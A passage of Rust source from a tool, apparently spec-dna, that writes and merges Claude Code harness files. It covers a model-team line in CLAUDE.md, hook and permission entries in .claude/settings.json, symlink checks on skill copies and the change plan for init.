        .chain(Skill::ALL.iter().map(|s| s.copy_path()))
        .collect()
}

/// The first part of `path`, from `root`, that is a symbolic link: a folder
/// above the file, or the file itself. Each copy is a real file (rule 2 of the
/// change `agents-skills`), and a link can lead out of `.agents/skills/`, for
/// example to `.claude/skills/`. A part that does not exist ends the search.
pub fn link_of(root: &std::path::Path, path: &str) -> Option<String> {
    let mut cur = root.to_path_buf();
    let mut shown = String::new();
    for part in path.split('/') {
        cur.push(part);
        if !shown.is_empty() {
            shown.push('/');
        }
        shown.push_str(part);
        let meta = std::fs::symlink_metadata(&cur).ok()?;
        if meta.file_type().is_symlink() {
            return Some(shown);
        }
    }
    None
}

/// Each of the 12 copy paths that is reached through a symbolic link, as
/// `(path of the copy, path of the link)`.
pub fn copy_links(root: &std::path::Path) -> Vec<(String, String)> {
    copy_paths()
        .into_iter()
        .filter_map(|p| link_of(root, &p).map(|l| (p, l)))
        .collect()
}

/// The findings for the symbolic links in the 12 copy paths, with the key
/// `agents-skills` (rule 2: each copy is a real file): one finding for each
/// link, at the path of the link. With `true` the real file is absent (SD504).
/// With `false` the configuration does not generate the file (SD502). `check`
/// drops each other finding of the paths that a link covers, because it would
/// read the file through the link.
pub fn link_diags(root: &std::path::Path, h: &Harness) -> Vec<Diag> {
    let Some(on) = h.agents_skills else {
        return Vec::new();
    };
    let mut links: Vec<String> = copy_links(root).into_iter().map(|(_, l)| l).collect();
    links.sort();
    links.dedup();
    links
        .into_iter()
        .map(|link| {
            let (code, message) = if on {
                (
                    Code::HarnessMissing,
                    format!(
                        "`{link}` is a symbolic link, and each copy in .agents/skills/ must be a real file; replace the link with the files, then run `spec-dna init`"
                    ),
                )
            } else {
                (
                    Code::AdapterOutdated,
                    format!(
                        "the configuration does not generate the copies in .agents/skills/, and `{link}` is a symbolic link; delete the link"
                    ),
                )
            };
            Diag {
                doc: link.clone(),
                path: link,
                line: 1,
                code,
                target: "file".to_string(),
                message,
                severity: code.severity(),
            }
        })
        .collect()
}

/// The folder of the skills of Claude Code.
pub const SKILLS_DIR: &str = ".claude/skills/";

/// The folder of the adapter skill of ADR 0003. It has its own marker, and the
/// harness never reads, writes or removes it.
const ADAPTER_SKILL: &str = ".claude/skills/spec-dna/SKILL.md";

/// Returns true for the file of a skill: `.claude/skills/<name>/SKILL.md`, one
/// folder level, except the adapter skill.
fn is_skill_path(path: &str) -> bool {
    path != ADAPTER_SKILL
        && path
            .strip_prefix(SKILLS_DIR)
            .and_then(|r| r.strip_suffix("/SKILL.md"))
            .is_some_and(|name| !name.is_empty() && !name.contains('/'))
}

/// Returns true for a file that the harness generates as a whole and that
/// `init --reconfigure` can remove: an agent file, a skill file or `REVIEW.md`.
pub fn is_generated_kind(path: &str) -> bool {
    path == REVIEW || is_skill_path(path) || (path.starts_with(AGENTS_DIR) && wanted(path))
}

/// Returns true for a path that the harness can write: an agent file in
/// `.claude/agents`, a skill file, `REVIEW.md`, `.claude/settings.json`,
/// `CLAUDE.md` and one of the 12 copies in `.agents/skills/`. `init` and
/// `check` read these paths. A reader that has no key `agents-skills` ignores
/// the copies.
pub fn wanted(path: &str) -> bool {
    path == CLAUDE
        || path == SETTINGS
        || path == REVIEW
        || is_skill_path(path)
        || is_copy_path(path)
        || path
            .strip_prefix(AGENTS_DIR)
            .is_some_and(|r| r.ends_with(".md") && !r.contains('/'))
}

/// After the removal of a skill file, removes its folder
/// (`.claude/skills/spec-dna-intent/`) if the folder is empty. A folder with
/// another file stays, and so does any error. For a copy in `.agents/skills/`,
/// it also removes the folders above that are empty then.
pub(crate) fn remove_empty_skill_dir(root: &std::path::Path, path: &str) {
    let copy = is_copy_path(path);
    if (is_skill_path(path) || copy)
        && let Some(dir) = std::path::Path::new(path).parent()
    {
        let _ = std::fs::remove_dir(root.join(dir));
        if copy {
            for up in [".agents/skills", ".agents"] {
                let _ = std::fs::remove_dir(root.join(up));
            }
        }
    }
}

/// The agent files that 0.5 wrote and 0.6 does not: `checker.md` became
/// `verifier.md`, and `spec-writer.md` ended. `init --reconfigure` removes an
/// unedited one, so a change of the configuration with it is still its own.
pub(crate) const OLD_AGENT_PATHS: [&str; 2] =
    [".claude/agents/checker.md", ".claude/agents/spec-writer.md"];

/// Returns true for a path that `init` writes for the harness, whatever the
/// configuration is. A change of `spec-dna.toml` with these files is still a
/// change of its own (SD503).
pub fn is_output_path(path: &str) -> bool {
    path == CLAUDE
        || path == SETTINGS
        || path == TEAM_PAGE
        || path == REVIEW
        || OLD_AGENT_PATHS.contains(&path)
        || OLD_SKILL_PATHS.contains(&path)
        || path
            .strip_prefix(AGENTS_DIR)
            .and_then(|r| r.strip_suffix(".md"))
            .is_some_and(|n| AGENT_DEFS.iter().any(|d| d.name == n))
        || skill_of_path(path, SKILLS_DIR)
}

// ---- The line of CLAUDE.md ----

fn shown_model(m: &Model) -> String {
    match m {
        Model::Id(s) => s.clone(),
        _ => "the main model".to_string(),
    }
}

/// The text of the model-team line, without the marker.
fn claude_body(h: &Harness) -> String {
    let adv = h.on(Role::Advisor);
    let mut s = format!(
        "Model team: {} builds. ",
        shown_model(&h.cfg(Role::Orchestrator).model)
    );
    if adv {
        s += &format!(
            "The advisor ({}) gives advice and writes no code. ",
            shown_model(&h.cfg(Role::Advisor).model)
        );
    }
    if h.on(Role::Verifier) {
        s += &format!(
            "`verifier` ({}) tests finished work. ",
            shown_model(&h.cfg(Role::Verifier).model)
        );
    }
    if h.on(Role::Researcher) {
        s += &format!(
            "`Explore` ({}) searches. ",
            shown_model(&h.cfg(Role::Researcher).model)
        );
    }
    if adv {
        // The rule of `higher-risk` is text only (D98): no hook sees a consult.
        s += "Consult the advisor only in a change of class `higher-risk` (the `class` of its `intent.md`): before you choose an approach, before you say that a task is done, and when the same error occurs twice. In other work, do not consult it. This rule is text: no gate checks it. Each consult sends the whole context at the advisor price, so consult before the context grows large. ";
        if h.cfg(Role::Advisor).agent != Model::None {
            s += "If the advisor tool is missing, fails or declines, brief `fallback-advisor`. ";
        }
    }
    if h.on(Role::Verifier) {
        s += "Run `verifier` before you say that a task is done. A trivial task needs only the one command that proves it. ";
    }
    if h.on(Role::Researcher) {
        s += "Send a search that needs more than one command, and a docs search, to `Explore`. Run a one-command search yourself. ";
    }
    if h.on(Role::Implementer) {
        s += "Give a code change to `implementer`. ";
    }
    if h.on(Role::CodeSimplifier) {
        s += "After the checks pass, give the diff to `code-simplifier`. ";
    }
    s += "Give a subagent that writes code or reviews work the model `sonnet` or `opus`, not `haiku`. For a small task that fits in this session, use no subagent. ";
    if adv {
        s += "If a file disagrees with the advice, tell the advisor in a second consult. ";
    }
    s
}

/// The model-team line of `CLAUDE.md`. Level `none` gives `None`.
pub fn claude_line(h: &Harness) -> Option<String> {
    if h.level == Level::None {
        return None;
    }
    let body = claude_body(h);
    Some(format!("{body}{}", marker_text(&body)))
}

/// A line of `CLAUDE.md` that holds a harness marker.
struct ClaudeLine<'a> {
    /// The offset of the line.
    start: usize,
    /// The offset after the line break.
    end: usize,
    version: &'a str,
    hash: &'a str,
    /// The text before the marker, without trailing white space.
    before: &'a str,
    /// The text after the marker on the same line.
    tail: &'a str,
}

impl ClaudeLine<'_> {
    /// Returns true if a person edited the line: the text before the marker
    /// no longer has the recorded hash, or text follows the marker.
    fn edited(&self) -> bool {
        hex(&hash_normalized(self.before)) != self.hash || !self.tail.trim().is_empty()
    }
}

/// Finds a valid harness marker anywhere in a line. Returns the position of
/// the marker, its version and hash, and the text after it. Prose that quotes
/// the form of the marker does not match.
fn marker_in(line: &str) -> Option<(usize, &str, &str, &str)> {
    let mut from = line.len();
    while let Some(m) = line[..from].rfind(OPEN) {
        let rest = &line[m + OPEN.len()..];
        if let Some(close) = rest.find(" -->")
            && let Some((version, hash)) = rest[..close].split_once(" h:")
        {
            let ok = !version.is_empty()
                && version
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b"._-+".contains(&b))
                && hash.len() == 16
                && hash.bytes().all(|b| b.is_ascii_hexdigit());
            if ok {
                return Some((m, version, hash, &rest[close + " -->".len()..]));
            }
        }
        from = m;
    }
    None
}

/// Finds each line of `CLAUDE.md` that holds a harness marker. The marker of
/// the spec-dna line (`<!-- spec-dna v`) does not match.
fn find_lines(text: &str) -> Vec<ClaudeLine<'_>> {
    let mut out = Vec::new();
    let mut start = 0;
    for l in text.split_inclusive('\n') {
        let end = start + l.len();
        let body = l.trim_end_matches(['\n', '\r']);
        if let Some((m, version, hash, tail)) = marker_in(body) {
            out.push(ClaudeLine {
                start,
                end,
                version,
                hash,
                before: body[..m].trim_end(),
                tail,
            });
        }
        start = end;
    }
    out
}

/// Finds the first line of `CLAUDE.md` that holds a harness marker.
fn find_line(text: &str) -> Option<ClaudeLine<'_>> {
    find_lines(text).into_iter().next()
}

/// Returns `text` without the span, and without the blank line before it.
fn cut_line(text: &str, start: usize, end: usize) -> String {
    let start = if text[..start].ends_with("\n\n") {
        start - 1
    } else {
        start
    };
    format!("{}{}", &text[..start], &text[end..])
}

/// Removes each harness line that no person edited, except the first `keep`
/// lines. A second line is a copy of the first. An edited copy stays.
fn drop_copies(text: &str, keep: usize) -> String {
    let mut text = text.to_string();
    loop {
        let found = find_lines(&text)
            .into_iter()
            .skip(keep)
            .find(|l| !l.edited())
            .map(|l| (l.start, l.end));
        match found {
            Some((start, end)) => text = cut_line(&text, start, end),
            None => return text,
        }
    }
}

/// Puts the model-team line into the text of `CLAUDE.md`, or removes it for
/// level `none`. A new line goes at the end, after a blank line. Never more
/// than one intact line stays.
pub fn upsert_claude(text: &str, h: &Harness) -> String {
    let Some(new) = claude_line(h) else {
        return remove_claude_line(text);
    };
    if let Some(l) = find_line(text) {
        let replaced = format!("{}{new}\n{}", &text[..l.start], &text[l.end..]);
        return drop_copies(&replaced, 1);
    }
    if text.trim().is_empty() {
        return format!("{new}\n");
    }
    let sep = if text.ends_with("\n\n") {
        ""
    } else if text.ends_with('\n') {
        "\n"
    } else {
        "\n\n"
    };
    format!("{text}{sep}{new}\n")
}

/// Removes the model-team line and the blank line before it. Intact copies
/// of the line go too.
pub fn remove_claude_line(text: &str) -> String {
    match find_line(text) {
        Some(l) => drop_copies(&cut_line(text, l.start, l.end), 0),
        None => text.to_string(),
    }
}

// ---- The merge into .claude/settings.json ----

const CONTEXT_HOOK: &str = "context-meter";
const FANOUT_HOOK: &str = "fanout-cap";
const PROTECT_HOOK: &str = "protect-tests";
const APPROVALS_HOOK: &str = "protect-approvals";
const CARD_HOOK: &str = "subagent-card";
const STATE_HOOK: &str = "return-state";
const FIX_HOOK: &str = "fix-limit";

/// One entry that the harness expects in `.claude/settings.json`.
#[derive(Clone, Debug, PartialEq)]
enum Want {
    Set {
        path: Vec<String>,
        value: Value,
    },
    Deny(String),
    /// A hook handler. No command: the hook is off.
    Hook {
        event: &'static str,
        matcher: &'static str,
        name: &'static str,
        command: Option<String>,
    },
}

impl Want {
    /// The JSON path, for a message.
    fn label(&self) -> String {
        match self {
            Want::Set { path, .. } => path.join("."),
            Want::Deny(t) => format!("permissions.deny[{t}]"),
            Want::Hook { event, name, .. } => format!("hooks.{event} (spec-dna hook {name})"),
        }
    }
}

fn s(x: &str) -> Value {
    Value::Str(x.to_string())
}

fn put(wants: &mut Vec<Want>, path: &[&str], value: Value) {
    let path: Vec<String> = path.iter().map(|p| p.to_string()).collect();
    if let Some(Want::Set { value: v, .. }) = wants
        .iter_mut()
        .find(|w| matches!(w, Want::Set { path: p, .. } if *p == path))
    {
        *v = value;
    } else {
        wants.push(Want::Set { path, value });
    }
}

fn context_command(h: &Harness) -> String {
    let mut c = String::from("spec-dna hook context-meter");
    if !h.context_meter.is_empty() {
        let l: Vec<String> = h.context_meter.iter().map(u32::to_string).collect();
        c += &format!(" --levels {}", l.join(","));
    }
    if h.subagent_meter > 0 {
        c += &format!(" --subagent {}", h.subagent_meter);
    }
    c + " 2>/dev/null || true"
}

/// Quotes a word for a POSIX shell: single quotes, and `'\''` for a quote.
pub fn shell_quote(word: &str) -> String {
    format!("'{}'", word.replace('\'', "'\\''"))
}

/// The command of the hook `protect-tests`: one `--test` for each glob.
fn protect_command(h: &Harness) -> String {
    let mut c = format!(
        "spec-dna hook protect-tests --mode {}",
        h.protect_tests.name()
    );
    for g in &h.tests {
        c += &format!(" --test {}", shell_quote(g));
    }
    c + " 2>/dev/null || true"
}

/// The command of the hook `protect-approvals`: one `--intent` for each folder
/// of the `intent` layer.
fn approvals_command(h: &Harness) -> String {
    let mut c = String::from("spec-dna hook protect-approvals");
    for d in &h.intent_dirs {
        c += &format!(" --intent {}", shell_quote(d));
    }
    c + " 2>/dev/null || true"
}

/// The command of the hooks `subagent-card` and `return-state` (design 0.8.2,
/// D105). A hook reads no `spec-dna.toml`, so the command carries the return
/// states and the agents as flags: 4 `--state` for 4 lines, one empty `--state`
/// for no state (only the card has it, because `[]` writes no `return-state`),
/// and one `--agent` for each name of `card-agents`. With the lines of 0.8.1 and
/// no `card-agents`, the command has no flag, as in 0.8.1.
fn card_command(h: &Harness, name: &str) -> String {
    let mut c = format!("spec-dna hook {name}");
    match h.states() {
        harness_text::States::Default => {}
        harness_text::States::Off => c += " --state=''",
        harness_text::States::Lines(lines) => {
            for l in &lines {
                c += &format!(" --state={}", shell_quote(l));
            }
        }
    }
    for a in h.card_agent_names() {
        c += &format!(" --agent={a}");
    }
    c + " 2>/dev/null || true"
}

/// The command of the hook `fix-limit`: the limit, one `--intent` for each
/// folder of the `intent` layer, and `--blocked` with the line of the state
/// "blocked", or with an empty value when the states are off (D105). Its 2
/// entries have this one command.
fn fix_command(h: &Harness) -> String {
    let limit = h.fix_limit.unwrap_or(0);
    let mut c = format!("spec-dna hook fix-limit --limit {limit}");
    for d in &h.intent_dirs {
        c += &format!(" --intent {}", shell_quote(d));
    }
    match h.states() {
        harness_text::States::Default => {}
        harness_text::States::Off => c += " --blocked=''",
        harness_text::States::Lines([_, _, _, blocked]) => {
            c += &format!(" --blocked={}", shell_quote(&blocked));
        }
    }
    c + " 2>/dev/null || true"
}

fn wants(h: &Harness) -> Vec<Want> {
    let mut w = Vec::new();
    if h.level != Level::None {
        for (m, e) in &h.efforts {
            if let (Some(id), true) = (model_id(m), *e != Effort::Inherit) {
                put(&mut w, &["modelSettings", &id, "effortLevel"], s(e.name()));
            }
        }
        let orch = h.cfg(Role::Orchestrator);
        if let Model::Id(m) = &orch.model {
            put(&mut w, &["model"], s(m));
            if let (Some(id), true) = (model_id(m), orch.effort != Effort::Inherit) {
                put(
                    &mut w,
                    &["modelSettings", &id, "effortLevel"],
                    s(orch.effort.name()),
                );
            }
        }
        if !orch.fallback.is_empty() {
            put(
                &mut w,
                &["fallbackModel"],
                Value::Arr(orch.fallback.iter().map(|m| s(m)).collect()),
            );
        }
        if let (true, Model::Id(m)) = (h.on(Role::Advisor), &h.cfg(Role::Advisor).model) {
            put(&mut w, &["advisorModel"], s(m));
        }
        if let (true, Model::Id(m)) = (h.on(Role::Helper), &h.cfg(Role::Helper).model) {
            put(&mut w, &["env", "CLAUDE_CODE_SUBAGENT_MODEL"], s(m));
        }
        for d in &h.deny {
            w.push(Want::Deny(d.clone()));
        }
    }
    w.push(Want::Hook {
        event: "PostToolUse",
        matcher: "*",
        name: CONTEXT_HOOK,
        command: h.context_hook_on().then(|| context_command(h)),
    });
    w.push(Want::Hook {
        event: "PreToolUse",
        matcher: "Workflow",
        name: FANOUT_HOOK,
        command: h.fanout_hook_on().then(|| {
            format!(
                "spec-dna hook fanout-cap --cap {} 2>/dev/null || true",
                h.fanout_cap
            )
        }),
    });
    w.push(Want::Hook {
        event: "PreToolUse",
        matcher: "Edit|Write",
        name: PROTECT_HOOK,
        command: h.protect_hook_on().then(|| protect_command(h)),
    });
    w.push(Want::Hook {
        event: "PreToolUse",
        matcher: "Bash",
        name: APPROVALS_HOOK,
        command: h.approvals_hook_on().then(|| approvals_command(h)),
    });
    // The matcher `.+` skips an internal agent with an empty `agent_type`.
    for (event, name, on) in [
        ("SubagentStart", CARD_HOOK, h.card_hook_on()),
        ("SubagentStop", STATE_HOOK, h.state_hook_on()),
    ] {
        w.push(Want::Hook {
            event,
            matcher: ".+",
            name,
            command: on.then(|| card_command(h, name)),
        });
    }
    // One entry for each event: the merge finds a handler by its event and its
    // name, so 2 entries of one name on one event would become one.
    for (event, matcher) in [
        ("PostToolUseFailure", "Bash"),
        ("PostToolUse", "Bash|Edit|Write"),
    ] {
        w.push(Want::Hook {
            event,
            matcher,
            name: FIX_HOOK,
            command: h.fix_hook_on().then(|| fix_command(h)),
        });
    }
    w
}

fn get_mut<'a>(v: &'a mut Value, key: &str) -> Option<&'a mut Value> {
    match v {
        Value::Obj(f) => f.iter_mut().find(|(k, _)| k == key).map(|(_, v)| v),
        _ => None,
    }
}

/// Returns the value of a key of an object. A missing key, or a value that is
/// not an object, gives a new empty object or replaces the value.
fn entry<'a>(v: &'a mut Value, key: &str) -> &'a mut Value {
    if !matches!(v, Value::Obj(_)) {
        *v = Value::Obj(Vec::new());
    }
    match v {
        Value::Obj(f) => {
            let i = match f.iter().position(|(k, _)| k == key) {
                Some(i) => i,
                None => {
                    f.push((key.to_string(), Value::Null));
                    f.len() - 1
                }
            };
            &mut f[i].1
        }
        _ => unreachable!("the value is an object"),
    }
}

fn get_path<'a>(doc: &'a Value, path: &[String]) -> &'a Value {
    path.iter().fold(doc, |v, k| v.get(k))
}

/// Returns true if a handler runs `spec-dna hook <name>`.
fn is_handler_of(handler: &Value, name: &str) -> bool {
    handler
        .get("command")
        .as_str()
        .and_then(|c| c.strip_prefix("spec-dna hook "))
        .and_then(|c| c.strip_prefix(name))
        .is_some_and(|rest| rest.is_empty() || rest.starts_with(' '))
}

fn apply_want(doc: &mut Value, want: &Want, remove_off: bool) {
    match want {
        Want::Set { path, value } => {
            let mut cur = &mut *doc;
            for k in path {
                cur = entry(cur, k);
            }
            *cur = value.clone();
        }
        Want::Deny(t) => {
            let deny = entry(entry(doc, "permissions"), "deny");
            if !matches!(deny, Value::Arr(_)) {
                *deny = Value::Arr(Vec::new());
            }
            if let Value::Arr(a) = deny
                && !a.iter().any(|x| x.as_str() == Some(t))
            {
                a.push(s(t));
            }
        }
        Want::Hook {
            event,
            matcher,
            name,
            command: Some(cmd),
        } => {
            let groups = entry(entry(doc, "hooks"), event);
            if !matches!(groups, Value::Arr(_)) {
                *groups = Value::Arr(Vec::new());
            }
            let Value::Arr(groups) = groups else { return };
            let mut found = false;
            for g in groups.iter_mut() {
                if let Some(Value::Arr(hs)) = get_mut(g, "hooks") {
                    for h in hs.iter_mut().filter(|h| is_handler_of(h, name)) {
                        found = true;
                        *entry(h, "command") = s(cmd);
                    }
                }
            }
            if !found {
                let handler = Value::Obj(vec![
                    ("type".into(), s("command")),
                    ("command".into(), s(cmd)),
                ]);
                groups.push(Value::Obj(vec![
                    ("matcher".into(), s(matcher)),
                    ("hooks".into(), Value::Arr(vec![handler])),
                ]));
            }
        }
        Want::Hook {
            event,
            name,
            command: None,
            ..
        } => {
            if !remove_off {
                return;
            }
            let Some(hooks) = get_mut(doc, "hooks") else {
                return;
            };
            let Some(Value::Arr(groups)) = get_mut(hooks, event) else {
                return;
            };
            groups.retain_mut(|g| {
                let Some(Value::Arr(hs)) = get_mut(g, "hooks") else {
                    return true;
                };
                let before = hs.len();
                hs.retain(|h| !is_handler_of(h, name));
                before == hs.len() || !hs.is_empty()
            });
            // An event with an empty list is of no use. This also clears the
            // `"SubagentStop": []` that 0.8.2 left (carry-fixes, rule 13).
            if groups.is_empty()
                && let Value::Obj(f) = hooks
            {
                f.retain(|(k, _)| k != event);
            }
        }
    }
}

fn satisfied(doc: &Value, want: &Want) -> bool {
    match want {
        Want::Set { path, value } => get_path(doc, path) == value,
        Want::Deny(t) => doc
            .get("permissions")
            .get("deny")
            .as_arr()
            .iter()
            .any(|x| x.as_str() == Some(t)),
        Want::Hook {
            event,
            name,
            command: Some(cmd),
            ..
        } => {
            // Each handler of the name must have the command, as `init` sets
            // it in each of them. One handler at least must exist.
            let handlers: Vec<&Value> = doc
                .get("hooks")
                .get(event)
                .as_arr()
                .iter()
                .flat_map(|g| g.get("hooks").as_arr())
                .filter(|h| is_handler_of(h, name))
                .collect();
            !handlers.is_empty()
                && handlers
                    .iter()
                    .all(|h| h.get("command").as_str() == Some(cmd))
        }
        Want::Hook { command: None, .. } => true,
    }
}

/// Removes `advisorModel` when the new configuration turns off the advisor of
/// the old one and the value is the model of the old one (ADR 0032). With the
/// key, Claude Code keeps an advisor that the configuration no longer names.
/// Another value is the value of a person, so it stays. Returns true if the key
/// goes.
fn remove_advisor_model(doc: &mut Value, old: &Harness, new: &Harness) -> bool {
    let on = |h: &Harness| h.level != Level::None && h.on(Role::Advisor);
    let Model::Id(was) = &old.cfg(Role::Advisor).model else {
        return false;
    };
    if !on(old) || on(new) || doc.get("advisorModel").as_str() != Some(was) {
        return false;
    }
    let Value::Obj(fields) = doc else {
        return false;
    };
    fields.retain(|f| f.0 != "advisorModel");
    true
}

/// Lists the keys that an old configuration set and a new one does not, and
/// that the file still has. spec-dna never deletes them. The one exception is
/// the key of [`remove_advisor_model`], which `doc` no longer has.
fn kept_keys(doc: &Value, old: &Harness, new: &Harness) -> Vec<String> {
    let now = wants(new);
    let mut out = Vec::new();
    for w in wants(old) {
        let still = now.iter().any(|n| match (&w, n) {
            (Want::Set { path: a, .. }, Want::Set { path: b, .. }) => a == b,
            (Want::Deny(a), Want::Deny(b)) => a == b,
            _ => false,
        });
        let present = match &w {
            Want::Set { path, .. } => *get_path(doc, path) != Value::Null,
            Want::Deny(_) => satisfied(doc, &w),
            Want::Hook { .. } => false,
        };
        if !still && present {
            out.push(format!(
                "kept {}: spec-dna no longer sets it; remove it by hand if you do not want it",
                w.label()
            ));
        }
    }
    out
}

/// Returns an error for a container that spec-dna writes into and that has the
/// wrong type. `init` would replace it and lose its data. `null` is no data.
fn shape_error(doc: &Value, ws: &[Want]) -> Option<String> {
    let check = |path: Vec<String>, array: bool| -> Option<String> {
        for i in 0..path.len() {
            let last = i + 1 == path.len();
            let ok = match get_path(doc, &path[..=i]) {
                Value::Null => true,
                Value::Arr(_) => last && array,
                Value::Obj(_) => !(last && array),
                _ => false,
            };
            if !ok {
                return Some(format!(
                    "{SETTINGS} is not valid for the harness: `{}` must be {}",
                    path[..=i].join("."),
                    if last && array {
                        "an array"
                    } else {
                        "an object"
                    }
                ));
            }
        }
        None
    };
    let path = |keys: &[&str]| keys.iter().map(|k| k.to_string()).collect::<Vec<_>>();
    ws.iter().find_map(|w| match w {
        Want::Set { path: p, .. } => check(p[..p.len() - 1].to_vec(), false),
        Want::Deny(_) => check(path(&["permissions", "deny"]), true),
        Want::Hook {
            event,
            command: Some(_),
            ..
        } => check(path(&["hooks", event]), true),
        Want::Hook { .. } => None,
    })
}

/// The commands of the hook handlers that the harness `h` writes in
/// `.claude/settings.json`.
pub fn hook_commands(h: &Harness) -> Vec<String> {
    wants(h)
        .into_iter()
        .filter_map(|w| match w {
            Want::Hook { command, .. } => command,
            _ => None,
        })
        .collect()
}

/// True if a hook handler is an entry of spec-dna: it is exactly the object that
/// the harness writes, `{"type": "command", "command": <c>}`, with `c` one of
/// `commands`. A command that only starts with `spec-dna hook` is no entry (a
/// shell runs the rest of it), and a handler with another type or another field
/// (`timeout`) is no entry either.
fn is_spec_dna_handler(handler: &Value, commands: &[String]) -> bool {
    let Value::Obj(fields) = handler else {
        return false;
    };
    fields.len() == 2
        && handler.get("type").as_str() == Some("command")
        && handler
            .get("command")
            .as_str()
            .is_some_and(|c| commands.iter().any(|w| w == c))
}

/// True if an object of the value has a key twice. A reader of JSON takes the
/// first or the last of the 2 values, so `get` cannot tell what a handler runs.
fn has_duplicate_key(v: &Value) -> bool {
    match v {
        Value::Obj(fields) => {
            fields
                .iter()
                .enumerate()
                .any(|(i, (k, _))| fields[..i].iter().any(|(o, _)| o == k))
                || fields.iter().any(|(_, c)| has_duplicate_key(c))
        }
        Value::Arr(items) => items.iter().any(has_duplicate_key),
        _ => false,
    }
}

/// Removes each empty object and each empty array, and sorts the keys of each
/// object, so that the equal JSON of 2 files gives equal values.
fn normalize(v: &mut Value) {
    match v {
        Value::Obj(fields) => {
            for (_, child) in fields.iter_mut() {
                normalize(child);
            }
            fields.retain(|(_, c)| {
                !matches!(c, Value::Obj(f) if f.is_empty())
                    && !matches!(c, Value::Arr(a) if a.is_empty())
            });
            fields.sort_by(|a, b| a.0.cmp(&b.0));
        }
        Value::Arr(items) => {
            for child in items.iter_mut() {
                normalize(child);
            }
        }
        _ => {}
    }
}

/// The JSON of a `.claude/settings.json` text without the entries of spec-dna
/// (ADR 0040, rule 6), or `None` if the text is not a JSON object: then the
/// file counts. The entries of spec-dna are each hook handler whose command is
/// exactly a command that the harness `h` writes (another command counts), and
/// the value of each key and each item of `permissions.deny` that the harness
/// `h` sets. A group of hooks that
/// has no handler left because of this goes. An empty object and an empty list
/// go, and the keys are sorted, so 2 texts with the same entries of a person
/// give 2 equal values. `check` compares the value of the head with the value
/// of the base.
pub fn settings_without_spec_dna(text: &str, h: &Harness) -> Option<Value> {
    let mut doc = parse_settings(text).ok()?;
    // A key twice in an object: the file counts.
    if has_duplicate_key(&doc) {
        return None;
    }
    let commands = hook_commands(h);
    let matchers: Vec<&str> = wants(h)
        .iter()
        .filter_map(|w| match w {
            Want::Hook {
                matcher,
                command: Some(_),
                ..
            } => Some(*matcher),
            _ => None,
        })
        .collect();
    for want in wants(h) {
        match want {
            Want::Set { path, .. } => {
                let Some((last, parents)) = path.split_last() else {
                    continue;
                };
                let mut cur = Some(&mut doc);
                for key in parents {
                    cur = cur.and_then(|v| get_mut(v, key));
                }
                if let Some(Value::Obj(fields)) = cur {
                    fields.retain(|(k, _)| k != last);
                }
            }
            Want::Deny(tool) => {
                if let Some(Value::Obj(perm)) = get_mut(&mut doc, "permissions")
                    && let Some((_, Value::Arr(items))) = perm.iter_mut().find(|(k, _)| k == "deny")
                {
                    items.retain(|x| x.as_str() != Some(tool.as_str()));
                }
            }
            Want::Hook { .. } => {}
        }
    }
    if let Some(Value::Obj(events)) = get_mut(&mut doc, "hooks") {
        for (_, groups) in events.iter_mut() {
            let Value::Arr(groups) = groups else {
                continue;
            };
            groups.retain_mut(|g| {
                let Value::Obj(fields) = g else {
                    return true;
                };
                let matcher = fields
                    .iter()
                    .find(|(k, _)| k == "matcher")
                    .and_then(|(_, m)| m.as_str())
                    .map(str::to_string);
                // Only the key `matcher` and the key `hooks`: the group that the
                // harness writes. Another key keeps the group in the value.
                let plain = fields.len() == 2 && matcher.is_some();
                let Some(Value::Arr(handlers)) = get_mut(g, "hooks") else {
                    return true;
                };
                let before = handlers.len();
                handlers.retain(|x| !is_spec_dna_handler(x, &commands));
                // The group goes when it held only handlers of the harness, and
                // its matcher is the matcher that the harness writes for one of
                // them. Else the matcher and the other keys stay, and they count.
                let whole = before > 0 && handlers.is_empty() && plain;
                !(whole && matcher.is_some_and(|m| matchers.iter().any(|w| *w == m)))
            });
        }
    }
    normalize(&mut doc);
    Some(doc)
}

fn parse_settings(text: &str) -> Result<Value, String> {
    let v = json::parse(text).map_err(|e| format!("{SETTINGS} is not valid JSON: {e}"))?;
    if !matches!(v, Value::Obj(_)) {
        return Err(format!(
            "{SETTINGS} is not valid for the harness: its root is not an object"
        ));
    }
    Ok(v)
}

// ---- The plan of `init` ----

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Action {
    Create,
    Change,
    Remove,
}

impl Action {
    pub fn name(self) -> &'static str {
        match self {
            Action::Create => "create",
            Action::Change => "change",
            Action::Remove => "remove",
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct FileChange {
    pub path: String,
    pub action: Action,
    /// A short description for the preview.
    pub note: String,
    /// The new text of the file. Empty for `Remove`.
    pub text: String,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Mode {
    /// `init` with an existing configuration. It writes, and it removes only
    /// an unedited skill file of 0.6 that 0.7.0 does not write.
    Upgrade,
    /// A new configuration, or `init --reconfigure`. It also removes the
    /// generated files that the configuration no longer produces.
    Reconfigure,
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Plan {
    pub changes: Vec<FileChange>,
    /// Lines that start with `kept`: a key or a file that spec-dna leaves.
    pub kept: Vec<String>,
    pub warnings: Vec<String>,
    /// The bytes that the harness adds to each request of the main session:
    /// the line of `CLAUDE.md`, the agent descriptions and the skill listing.
    /// `REVIEW.md` adds none.
    pub request_bytes: usize,
    /// The part of `request_bytes` that the skill listing gives.
    pub skill_bytes: usize,
}

/// Returns the name of an agent file: the `name` of its front matter, else the
/// file stem.
fn agent_name(path: &str, text: &str) -> String {
    let mut lines = text.lines();
    if lines.next().map(str::trim_end) == Some("---") {
        for l in lines {
            if l.trim_end() == "---" {
                break;
            }
            if let Some(v) = l.strip_prefix("name:") {
                return v.trim().trim_matches(['"', '\'']).to_string();
            }
        }
    }
    let file = path.rsplit('/').next().unwrap_or(path);
    file.strip_suffix(".md").unwrap_or(file).to_string()
}

/// Finds the roles whose agent name belongs to a file that spec-dna did not
/// generate. `existing` holds (path, text) of the files that exist. spec-dna
/// never replaces such a file. Returns (role, path of the file).
pub fn name_conflicts(existing: &[(String, String)]) -> Vec<(Role, String)> {
    let mut out = Vec::new();
    for def in &AGENT_DEFS {
        for (p, t) in existing {
            if p.starts_with(AGENTS_DIR)
                && wanted(p)
                && !has_marker(t)
                && (*p == def.path() || agent_name(p, t) == def.name)
            {
                out.push((def.role, p.clone()));
            }
        }
    }
    out
}

/// Returns the paths of the agent files of the project (design 0.8.2, D105):
